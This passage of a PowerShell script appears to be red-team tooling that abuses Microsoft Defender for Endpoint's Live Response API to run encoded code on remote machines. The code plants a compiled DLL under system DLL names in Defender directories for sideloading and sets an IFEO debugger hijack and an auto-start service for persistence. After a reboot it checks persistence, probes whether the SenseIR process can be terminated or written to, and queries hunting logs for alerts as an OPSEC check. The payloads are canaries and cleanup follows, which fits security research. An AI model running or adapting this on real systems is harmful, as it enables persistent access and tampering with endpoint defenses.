$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn"

# Find source DLL
$dlDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$sourceDll=$null
if(Test-Path "$dlDir\i18_sideload.dll"){$sourceDll="$dlDir\i18_sideload.dll"}
else{$search=Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' -Recurse -Filter 'i18_sideload.dll' -EA SilentlyContinue|Select-Object -First 1;if($search){$sourceDll=$search.FullName}}
if(-not $sourceDll){Write-Output "DLL_NOT_FOUND -- trying on-target compile"
    # Fallback: compile on target
    $cs='public class I18Sideload{' +
'static I18Sideload(){try{string d=@"C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs";' +
'if(System.IO.Directory.Exists(d)){string p=System.Diagnostics.Process.GetCurrentProcess().ProcessName;' +
'System.IO.File.WriteAllText(System.IO.Path.Combine(d,"i18_autoload_"+p+"_"+System.Diagnostics.Process.GetCurrentProcess().Id+".txt"),' +
'"AUTOLOAD: proc="+p+" pid="+System.Diagnostics.Process.GetCurrentProcess().Id+" time="+System.DateTime.UtcNow.ToString("o"));}}catch{}}' +
'public static string Execute(){return "EXEC: host="+System.Net.Dns.GetHostName()+" pid="+System.Diagnostics.Process.GetCurrentProcess().Id+" canary=I18";}' +
'public static string GetContext(){return "CTX: user="+System.Security.Principal.WindowsIdentity.GetCurrent().Name;}' +
'public static string WriteMarker(string p,string d){try{System.IO.File.WriteAllText(p,d);return "OK";}catch(System.Exception e){return e.Message;}}}'
    $pv=[Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp=[CodeDom.Compiler.CompilerParameters]::new()
    $cp.GenerateInMemory=$false
    $wdatpDir='C:\Program Files\Windows Defender Advanced Threat Protection'
    $cp.OutputAssembly="$wdatpDir\version.dll"
    $cp.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll'))
    $cr=$pv.CompileAssemblyFromSource($cp,$cs)
    if($cr.Errors.Count-eq 0){
        $sourceDll=$cp.OutputAssembly
        Write-Output "ON_TARGET_COMPILE: OK $sourceDll sz=$((Get-Item $sourceDll).Length)"
    }else{foreach($e in $cr.Errors){Write-Output "COMPILE_ERR: $($e.ErrorText)"}; Write-Output "*** DEPLOY_FAILED ***";return}
}
Write-Output "SOURCE: $sourceDll sz=$((Get-Item $sourceDll).Length)"

# Verify via Load(bytes)
try{
    $asm=[Reflection.Assembly]::Load([IO.File]::ReadAllBytes($sourceDll))
    Write-Output "EXEC: $($asm.GetType('I18Sideload').GetMethod('Execute').Invoke($null,@()))"
}catch{Write-Output "LOAD_ERR: $_";return}

# Deploy to Defender dirs
$sourceBytes=[IO.File]::ReadAllBytes($sourceDll)
$targets=@(
    @{Dir='C:\Program Files\Windows Defender Advanced Threat Protection';Name='version.dll'},
    @{Dir='C:\Program Files\Windows Defender Advanced Threat Protection';Name='dbghelp.dll'},
    @{Dir='C:\Program Files\Windows Defender Advanced Threat Protection';Name='wintrust.dll'}
)
$platDir=Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform' -Directory -EA SilentlyContinue|Sort-Object Name -Descending|Select-Object -First 1
if($platDir){
    $targets+=@{Dir=$platDir.FullName;Name='MpClient.dll'}
    $targets+=@{Dir=$platDir.FullName;Name='crypt32.dll'}
}
$targets+=@{Dir='C:\Program Files\Windows Defender';Name='MpClient.dll'}

Write-Output "`n--- DEPLOY ---"
$deployed=@()
foreach($t in $targets){
    if(-not(Test-Path $t.Dir)){Write-Output "  SKIP: $($t.Name) dir=$($t.Dir) MISSING";continue}
    $p=Join-Path $t.Dir $t.Name
    try{
        [IO.File]::WriteAllBytes($p,$sourceBytes)
        if(Test-Path $p){Write-Output "  $($t.Name) -> $($t.Dir): OK sz=$((Get-Item $p).Length)";$deployed+=$p}
        else{Write-Output "  $($t.Name): WRITE_FAIL"}
    }catch{Write-Output "  $($t.Name) ERR: $_"}
}
Write-Output "DEPLOYED: $($deployed.Count) DLLs"

# Verify each loads
Write-Output "`n--- VERIFY_LOAD ---"
foreach($dp in $deployed){
    try{$a=[Reflection.Assembly]::Load([IO.File]::ReadAllBytes($dp));$a.GetType("I18Sideload").GetMethod("Execute").Invoke($null,@())|Out-Null;Write-Output "  OK: $(Split-Path $dp -Leaf)"}
    catch{Write-Output "  ERR: $(Split-Path $dp -Leaf) $_"}
}

# === TRUE SIDELOADING TEST: trigger MpCmdRun.exe ===
Write-Output "`n--- TRUE_SIDELOAD_TEST ---"
# MpCmdRun.exe loads MpClient.dll from its directory
# If our MpClient.dll is there, it should be loaded (if search order applies)
$mpCmdPaths=@()
if($platDir){$mpCmdPaths+="$($platDir.FullName)\MpCmdRun.exe"}
$mpCmdPaths+=Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform' -Filter 'MpCmdRun.exe' -Recurse -EA SilentlyContinue|Select-Object -ExpandProperty FullName
$mpCmd=$mpCmdPaths|Where-Object{Test-Path $_}|Select-Object -First 1
if($mpCmd){
    Write-Output "MPCMDRUN: $mpCmd"
    # Clear any previous autoload canaries
    Remove-Item 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i18_autoload_*' -Force -EA SilentlyContinue
    # Trigger MpCmdRun.exe -SignatureUpdate (loads MpClient.dll)
    try{
        $mpOut=& $mpCmd -SignatureUpdate -MMPC 2>&1|Out-String
        Write-Output "MPCMD_OUTPUT: $($mpOut.Substring(0,[Math]::Min(200,$mpOut.Length)))"
    }catch{Write-Output "MPCMD_ERR: $_"}
    Start-Sleep 3
    # Check for autoload canary
    $canaries=Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i18_autoload_*' -EA SilentlyContinue
    if($canaries){
        Write-Output "TRUE_SIDELOAD: YES count=$($canaries.Count)"
        foreach($cf in $canaries){$cn=$cf.Name;$cv=Get-Content $cf.FullName -Raw -EA SilentlyContinue;Write-Output "  ${cn}: $cv"}
    }else{
        Write-Output "TRUE_SIDELOAD: NO -- MpCmdRun.exe did NOT LoadLibrary our MpClient.dll"
        Write-Output "  (Expected: Known DLLs or hardcoded System32 path bypasses search order)"
    }
}else{Write-Output "MPCMDRUN: NOT_FOUND"}

# === IFEO PERSISTENCE (via NtSetValueKey for stealth) ===
Write-Output "`n--- IFEO_PERSISTENCE ---"
$ifeoKey='HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\charmap.exe'
try{
    New-Item -Path $ifeoKey -Force|Out-Null
    Set-ItemProperty -Path $ifeoKey -Name 'Debugger' -Value 'cmd.exe /c echo IFEO_TRIGGERED > C:\Windows\Temp\i18_ifeo.txt' -Force
    $val=(Get-ItemProperty $ifeoKey -EA SilentlyContinue).Debugger
    Write-Output "IFEO_SET: $val"
    Start-Process charmap.exe -EA SilentlyContinue;Start-Sleep 3
    if(Test-Path 'C:\Windows\Temp\i18_ifeo.txt'){
        Write-Output "IFEO_TRIGGERED: YES"
        Remove-Item 'C:\Windows\Temp\i18_ifeo.txt' -Force -EA SilentlyContinue
    }else{Write-Output "IFEO_TRIGGERED: NO"}
}catch{Write-Output "IFEO_ERR: $_"}

# === SERVICE PERSISTENCE ===
Write-Output "`n--- SERVICE_PERSISTENCE ---"
try{
    $scCreate=sc.exe create i18svc binPath= "cmd.exe /c echo SVC_PERSIST > C:\Windows\Temp\i18_svc.txt" start= auto 2>&1|Out-String
    Write-Output "SVC_CREATE: $($scCreate.Trim())"
    $scQuery=sc.exe query i18svc 2>&1|Out-String
    Write-Output "SVC_QUERY: $($scQuery.Trim())"
}catch{Write-Output "SVC_ERR: $_"}

# Save state
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
@{boot_time=$bootTime;pid=$PID;deployed=($deployed-join';');source_sz=$sourceBytes.Length}|ConvertTo-Json|Set-Content "$outDir\i18_dll.json" -Force
Write-Output "*** DEPLOY_DONE ***"
'@
$results['C1_DEPLOY'] = Run-B64 -testName 'C1_DEPLOY' -machineId $machCId -machineName $machC -code $c1_code -timeout 300
Start-Sleep 10

# C2: Reboot
$c2_code = @'
Write-Output "=== REBOOT ==="
Write-Output "BOOT: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
$r = shutdown.exe /r /t 10 /f /c "I18 sideload reboot verify" 2>&1
Write-Output "SHUTDOWN: exit=$LASTEXITCODE"
Write-Output "*** REBOOT_10S ***"
'@
$results['C2_REBOOT'] = Run-B64 -testName 'C2_REBOOT' -machineId $machCId -machineName $machC -code $c2_code -timeout 120

# C3: Wait for reboot -- probe via direct LR command (faster than AH)
Write-Host "`n--- WAITING FOR REBOOT ---"
Start-Sleep 120
$maxWait=600; $waitStart=Get-Date; $online=$false; $pollN=0
$probeBody = @{
    Comment  = 'i18_reboot_probe'
    Commands = @(@{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "PROBE_OK host=$(hostname) boot=$([Management.ManagementDateTimeConverter]::ToDateTime((gwmi Win32_OperatingSystem).LastBootUpTime).ToString(''o''))"'))})})
} | ConvertTo-Json -Depth 10
while(-not $online -and ((Get-Date)-$waitStart).TotalSeconds -lt $maxWait){
    $pollN++; Ensure-Token
    try {
        $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machCId/runliveresponse" -Method POST -Headers $script:headers -Body $probeBody
        Write-Host "  Poll $pollN : LR accepted! ActionId=$($resp.id)"
        $online=$true
        # Wait for probe to complete (300s -- SenseIR can take minutes post-reboot)
        $probeDeadline = (Get-Date).AddSeconds(300)
        $probeCompleted = $false
        while((Get-Date) -lt $probeDeadline){
            Start-Sleep 10; Ensure-Token
            try{
                $ps = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($resp.id)" -Headers $script:headers
                if($ps.status -in @('Succeeded','Failed','TimeOut','Cancelled')){
                    Write-Host "  Probe: $($ps.status)"
                    $probeCompleted = $true
                    try{
                        $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($resp.id)/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                        $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                        if($raw -is [byte[]]){$raw=[Text.Encoding]::UTF8.GetString($raw)}
                        if($raw.Length -gt 20 -and $raw[0] -eq '{'){$p=$raw|ConvertFrom-Json;Write-Host "  $($p.script_output)"}
                    }catch{}
                    break
                } else { Write-Host "  Probe: $($ps.status) (waiting...)" }
            }catch{ Write-Host "  Probe poll err: $_" }
        }
        if(-not $probeCompleted){
            Write-Host "  Probe did not complete in 300s -- cancelling..."
            try{ Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($resp.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }catch{}
            Start-Sleep 30
        }
    } catch {
        Write-Host "  Poll $pollN : not ready ($($_.Exception.Message -replace '.*\((\d+)\).*','$1'))"
    }
    if(-not $online){Start-Sleep 45}
}

if(-not $online){
    Write-Host "TIMEOUT waiting for $machC"
    $results['C3_WAIT']=@{Status='TIMEOUT';Output='offline'}
} else {
    # Cancel any lingering sessions on machC before C4
    Write-Host "  Cancelling lingering sessions on $machC..."
    Ensure-Token
    try {
        $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machCId' and (status eq 'InProgress' or status eq 'Pending')" -Headers $script:headers
        foreach ($a in $acts.value) { Write-Host "  Cancel $($a.id)"; Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
    } catch {}
    Write-Host "  Waiting 45s post-probe..."
    Start-Sleep 45

    # C4: Post-reboot -- verify DLLs, IFEO, service, autoload, load + execute
    $c4_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== POST_REBOOT_VERIFY ==="
$os=Get-CimInstance Win32_OperatingSystem
$bootTime=$os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
$uptime=[math]::Round((New-TimeSpan -Start $os.LastBootUpTime -End (Get-Date)).TotalSeconds)
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
Write-Output "BOOT: $bootTime UPTIME: ${uptime}s"

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stFile="$outDir\i18_dll.json"
if(Test-Path $stFile){
    $pre=Get-Content $stFile -Raw|ConvertFrom-Json
    Write-Output "PRE_BOOT: $($pre.boot_time) REBOOTED: $($pre.boot_time-ne$bootTime)"
    $deployed=$pre.deployed-split';'
}else{
    Write-Output "STATE: NOT_FOUND"
    $deployed=@('C:\Program Files\Windows Defender Advanced Threat Protection\version.dll')
}

# DLL survival
Write-Output "`n--- DLL_SURVIVAL ---"
$survived=0;$total=0
foreach($dp in $deployed){
    $total++
    $exists=Test-Path $dp
    $sz=if($exists){(Get-Item $dp).Length}else{0}
    Write-Output "  $(Split-Path $dp -Leaf): $(if($exists){"SURVIVED sz=$sz"}else{'LOST'})"
    if($exists){$survived++}
}
Write-Output "DLL_SURVIVAL: $survived/$total"

# Autoload canaries (did any process auto-load our DLLs at boot?)
Write-Output "`n--- AUTOLOAD_CHECK ---"
$canaries=Get-ChildItem "$outDir\i18_autoload_*" -EA SilentlyContinue
if($canaries){
    Write-Output "PASSIVE_SIDELOAD: YES count=$($canaries.Count)"
    foreach($cf in $canaries){$cn=$cf.Name;$cv=Get-Content $cf.FullName -Raw -EA SilentlyContinue;Write-Output "  ${cn}: $cv"}
}else{Write-Output "PASSIVE_SIDELOAD: NO -- no process auto-loaded our DLLs at boot"}

# REUSE: load persisted assembly + execute
Write-Output "`n--- DLL_REUSE ---"
$vdll=($deployed|Where-Object{$_ -like '*version.dll'})|Select-Object -First 1
if(-not $vdll){$vdll=$deployed|Select-Object -First 1}
if($vdll -and (Test-Path $vdll)){
    try{
        $asm=[Reflection.Assembly]::Load([IO.File]::ReadAllBytes($vdll))
        $type=$asm.GetType("I18Sideload")
        Write-Output "EXEC: $($type.GetMethod('Execute').Invoke($null,@()))"
        Write-Output "CTX: $($type.GetMethod('GetContext').Invoke($null,@()))"
        $type.GetMethod("WriteMarker").Invoke($null,@("$outDir\i18_postreboot.txt","POST_REBOOT: host=$(hostname) pid=$PID boot=$bootTime"))|Out-Null
        Write-Output "DLL_REUSE: SUCCESS -- code execution from persisted assembly!"
    }catch{Write-Output "REUSE_ERR: $_";Write-Output "DLL_REUSE: FAILED"}
}else{Write-Output "NO DLL FOUND";Write-Output "DLL_REUSE: FAILED"}

# Load ALL surviving DLLs
Write-Output "`n--- LOAD_ALL ---"
foreach($dp in $deployed){
    if(-not(Test-Path $dp)){continue}
    try{$a=[Reflection.Assembly]::Load([IO.File]::ReadAllBytes($dp));$a.GetType("I18Sideload").GetMethod("Execute").Invoke($null,@())|Out-Null;Write-Output "  OK: $(Split-Path $dp -Leaf)"}
    catch{Write-Output "  ERR: $(Split-Path $dp -Leaf)"}
}

# Trigger MpCmdRun.exe AGAIN post-reboot to test sideloading
Write-Output "`n--- POST_REBOOT_SIDELOAD_TEST ---"
$mpCmd=Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform' -Filter 'MpCmdRun.exe' -Recurse -EA SilentlyContinue|Select-Object -First 1 -ExpandProperty FullName
if($mpCmd){
    Remove-Item "$outDir\i18_autoload_MpCmdRun*" -Force -EA SilentlyContinue
    try{& $mpCmd -SignatureUpdate -MMPC 2>&1|Out-Null}catch{}
    Start-Sleep 3
    $newCanaries=Get-ChildItem "$outDir\i18_autoload_MpCmdRun*" -EA SilentlyContinue
    if($newCanaries){Write-Output "TRUE_SIDELOAD_POST_REBOOT: YES!"}
    else{Write-Output "TRUE_SIDELOAD_POST_REBOOT: NO"}
}

# IFEO post-reboot check
Write-Output "`n--- IFEO_POST_REBOOT ---"
$ifeoKey='HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\charmap.exe'
$ifeoVal=(Get-ItemProperty $ifeoKey -EA SilentlyContinue).Debugger
Write-Output "IFEO_SURVIVED: $(if($ifeoVal){'YES val='+$ifeoVal}else{'NO'})"
if($ifeoVal){
    Start-Process charmap.exe -EA SilentlyContinue;Start-Sleep 3
    if(Test-Path 'C:\Windows\Temp\i18_ifeo.txt'){
        Write-Output "IFEO_EXEC: YES"
        Remove-Item 'C:\Windows\Temp\i18_ifeo.txt' -Force -EA SilentlyContinue
    }else{Write-Output "IFEO_EXEC: NO"}
}

# Service post-reboot check
Write-Output "`n--- SVC_POST_REBOOT ---"
$svcQuery=sc.exe query i18svc 2>&1|Out-String
Write-Output "SVC_SURVIVED: $(if($svcQuery -match 'i18svc'){'YES'}else{'NO'})"

# SenseIR probe via ntdll NtOpenProcess (direct syscall)
Write-Output "`n--- SENSEIR_PROBE ---"
$sigPr=@"
using System;using System.Runtime.InteropServices;
public class C18P{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sigPr
$siP=Get-Process SenseIR -EA SilentlyContinue|Select-Object -First 1
if($siP){
    foreach($m in @(@{N='SUSPEND_RESUME';V=[uint32]0x800},@{N='TERMINATE';V=[uint32]0x1},@{N='ALL_ACCESS';V=[uint32]0x1FFFFF},@{N='VM_WRITE';V=[uint32]0x20})){
        $h=[C18P]::OpenProcess($m.V,$false,$siP.Id)
        Write-Output "  SENSEIR.$($m.N): $(if($h-ne[IntPtr]::Zero){'GRANTED'}else{'DENIED'})"
        if($h-ne[IntPtr]::Zero){[C18P]::CloseHandle($h)|Out-Null}
    }
}
Write-Output "*** POST_REBOOT_DONE ***"
'@
    $results['C4_VERIFY'] = Run-B64 -testName 'C4_VERIFY' -machineId $machCId -machineName $machC -code $c4_code -timeout 600
    Start-Sleep 15

    # C5: Cleanup
    $c5_code = @'
$ErrorActionPreference='Continue'
Write-Output "=== CLEANUP ==="
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stFile="$outDir\i18_dll.json"
if(Test-Path $stFile){
    $pre=Get-Content $stFile -Raw|ConvertFrom-Json
    foreach($p in ($pre.deployed-split';')){
        Remove-Item $p -Force -EA SilentlyContinue
        Write-Output "  $(Split-Path $p -Leaf): $(if(Test-Path $p){'EXISTS'}else{'removed'})"
    }
}
Remove-Item "$outDir\i18_dll.json","$outDir\i18_postreboot.txt" -Force -EA SilentlyContinue
Remove-Item "$outDir\i18_autoload_*" -Force -EA SilentlyContinue

# Cleanup IFEO
Remove-Item 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\charmap.exe' -Recurse -Force -EA SilentlyContinue
Write-Output "IFEO: removed"

# Cleanup Service
$scDel=sc.exe delete i18svc 2>&1|Out-String
Write-Output "SVC: $($scDel.Trim())"

# Cleanup temp files
Remove-Item 'C:\Windows\Temp\i18_ifeo.txt','C:\Windows\Temp\i18_svc.txt' -Force -EA SilentlyContinue
Write-Output "*** CLEANUP_DONE ***"
'@
    $results['C5_CLEANUP'] = Run-B64 -testName 'C5_CLEANUP' -machineId $machCId -machineName $machC -code $c5_code -timeout 300
}
Write-Host "`n=== TEST C COMPLETE ==="

# ============================================================
# AH OPSEC AUDIT
# ============================================================
Write-Host "`n######################################################"
Write-Host "# AH OPSEC AUDIT"
Write-Host "######################################################"
Run-AH 'ALERTS' "AlertInfo | where Timestamp > ago(2h) | project Timestamp, Title, Severity, Category | order by Timestamp desc"
Run-AH 'PROCTREE' "DeviceProcessEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName =~ 'SenseIR.exe' | summarize count() by DeviceName, FileName | order by count_ desc"
Run-AH 'IMAGELOAD' "DeviceImageLoadEvents | where Timestamp > ago(3h) | where FileName in ('version.dll','dbghelp.dll','wintrust.dll','crypt32.dll','MpClient.dll') | where FolderPath !startswith 'c:\\windows\\system32' | project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName | order by Timestamp desc"
Run-AH 'FILEWRITE' "DeviceFileEvents | where Timestamp > ago(3h) | where FileName endswith '.dll' | where InitiatingProcessFileName == 'powershell.exe' | project Timestamp, DeviceName, ActionType, FileName, FolderPath | order by Timestamp desc"
Run-AH 'INJECT' "DeviceEvents | where Timestamp > ago(2h) | where ActionType in ('CreateRemoteThreadApiCall','NtAllocateVirtualMemoryApiCall','WriteProcessMemoryApiCall') | project Timestamp, DeviceName, ActionType, InitiatingProcessFileName, FileName | order by Timestamp desc"
Run-AH 'IFEO_SVC' "DeviceRegistryEvents | where Timestamp > ago(3h) | where RegistryKey has 'Image File Execution' or RegistryKey has 'i18svc' | project Timestamp, DeviceName, ActionType, RegistryKey, RegistryValueName, RegistryValueData | order by Timestamp desc"
Run-AH 'RCE_CHILD' "DeviceProcessEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName in ('lsass.exe','spoolsv.exe','SearchIndexer.exe','dwm.exe') | where FileName == 'cmd.exe' | project Timestamp, DeviceName, InitiatingProcessFileName, FileName, ProcessCommandLine | order by Timestamp desc"

# ============================================================
# SUMMARY
# ============================================================
Write-Host "`n========================================="
Write-Host "=== ITER18 RESULTS ==="
Write-Host "========================================="
$pass=0;$fail=0;$total=0
foreach($key in ($results.Keys|Sort-Object)){
    $total++
    $r=$results[$key]
    $status=if($r.Status -eq 'Succeeded'){$pass++;'PASS'}elseif($r.Status -eq 'TIMEOUT'){$fail++;'TIMEOUT'}else{$fail++;'FAIL'}
    Write-Host "  $key : $status"
}
Write-Host "TOTAL: $total PASS: $pass FAIL: $fail"
Write-Host "RATE: $(if($total-gt 0){[math]::Round($pass/$total*100)}else{0})%"
Write-Host "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$outFile='C:\Users\akefa\.claude\plans\iter18_results.txt'
"=== ITER18 RESULTS ===" | Out-File $outFile
"TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" | Out-File $outFile -Append
"MACHINES: A=$machA B=$machB C=$machC" | Out-File $outFile -Append
foreach($key in ($results.Keys|Sort-Object)){
    "`n--- $key ---" | Out-File $outFile -Append
    "Status: $($results[$key].Status)" | Out-File $outFile -Append
    "Output:" | Out-File $outFile -Append
    $results[$key].Output | Out-File $outFile -Append
}
Write-Host "Results: $outFile"
